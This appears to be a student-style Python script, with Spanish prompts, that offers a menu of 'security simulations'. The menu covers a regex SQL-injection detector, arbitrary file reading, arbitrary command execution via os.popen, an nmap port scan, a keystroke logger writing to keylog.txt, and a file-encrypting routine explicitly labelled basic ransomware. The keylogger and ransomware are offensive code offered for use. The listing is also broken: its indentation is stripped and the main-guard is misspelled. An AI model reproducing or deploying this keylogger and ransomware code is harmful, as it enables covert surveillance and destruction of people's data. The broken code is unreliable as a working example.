''' 
import re 
import os 
import nmap 
from pynput import keyboard 
from cryptography.fernet import Fernet 

def sql_injection(user_input): 

#Patrones regex para detectar SQL injection 
sql_patterns = [ 

r"(?i)('|\")\s*or\s+1\s*=\s*1",    
r"(?i)(\w+)\s*=\s*(\w+)\s*--",     
r"(?i)(\w+)\s*like\s*['\"].+['\"]",  
r"(?i);.*--",                      
r"(?i)(\w+)\s*=\s*(\w+)\s*or",    
] 

for pattern in sql_patterns: 
if re.search(pattern, user_input): 
return True 
return False 
def lfi_simulation(file_path): 
try: 

with open(file_path, 'r') as file: 
print(file.read()) 
except FileNotFoundError: 
print("Archivo no encontrado.") 
except Exception as e: 
print(f"Error al acceder al archivo: {e}") 
def rce_simulation(command): 
try: 

output = os.popen(command).read() 
print(f"Resultado del comando:\n{output}") 
except Exception as e: 
print(f"Error al ejecutar el comando: {e}") 

def network_scan(target): 
scanner = nmap.PortScanner() 
scanner.scan(target, '1-1024') 

for host in scanner.all_hosts(): 
print(f"\nHost: {host} ({scanner[host].hostname()})") 
print(f"Estado: {scanner[host].state()}") 
for proto in scanner[host].all_protocols(): 
print(f"\nProtocolo: {proto}") 
ports = scanner[host][proto].keys() 
for port in sorted(ports): 
print(f"Puerto: {port} Estado: {scanner[host][proto][port]['state']}") 

def start_keylogger(): 
def on_press(key): 
try: 
with open("keylog.txt", "a") as file: 
file.write(f"{key.char}") 
except AttributeError: 
with open("keylog.txt", "a") as file: 
file.write(f"{key}") 

with keyboard.Listener(on_press=on_press) as listener: 
listener.join() 

def encrypt_file(file_path): 
key = Fernet.generate_key() 
cipher = Fernet(key) 
try: 
with open(file_path, 'rb') as file: 
data = file.read() 
encrypted_data = cipher.encrypt(data) 
with open(file_path, 'wb') as file: 
file.write(encrypted_data) 
print(f"\n*Archivo {file_path} cifrado.*") 
print(f"\nClave para descifrar: {key.decode()}") 
except Exception as e: 
print(f"\nError cifrando archivo: {e}") 

def main(): 
while True: 
print("\n---------- MENÚ PRINCIPAL ----------\n") 
print("1. Detectar SQL Injection") 
print("2. Simular LFI") 
print("3. Simular RCE") 
print("4. Escanear red") 
print("5. Iniciar keylogger") 
print("6. Cifrar archivo (Ransomware básico)") 
print("7. Salir") 
option = input("\nDigite el número de opción que desea ejecutar: ") 
if option == "1": 
user_input = input("Introduce una consulta SQL: ") 
if sql_injection(user_input): 
print("*Posible intento de SQL Injection detectado.*") 

else: 
print("Consulta segura.") 
elif option == "2": 
file_path = input("\nIntroduce la ruta del archivo a leer: ") 
lfi_simulation(file_path) 
elif option == "3": 
command = input("\nIntroduce un comando a ejecutar: ") 
rce_simulation(command) 
elif option == "4": 
target = input("\nIntroduce la IP o rango a escanear (e.g., 192.168.1.0/24): ") 
network_scan(target) 
elif option == "5": 
print("\nIniciando keylogger... (Ctrl+C para detener)") 
start_keylogger() 
elif option == "6": 
file_path = input("\nIntroduce el archivo a cifrar: ") 
encrypt_file(file_path) 
elif option == "7": 
print("Saliendo del sistema") 
break 
else: 

print("- Opción no válida. Digite una opción válida. -") 
if _name_ == "_main_": 
main() 
'''
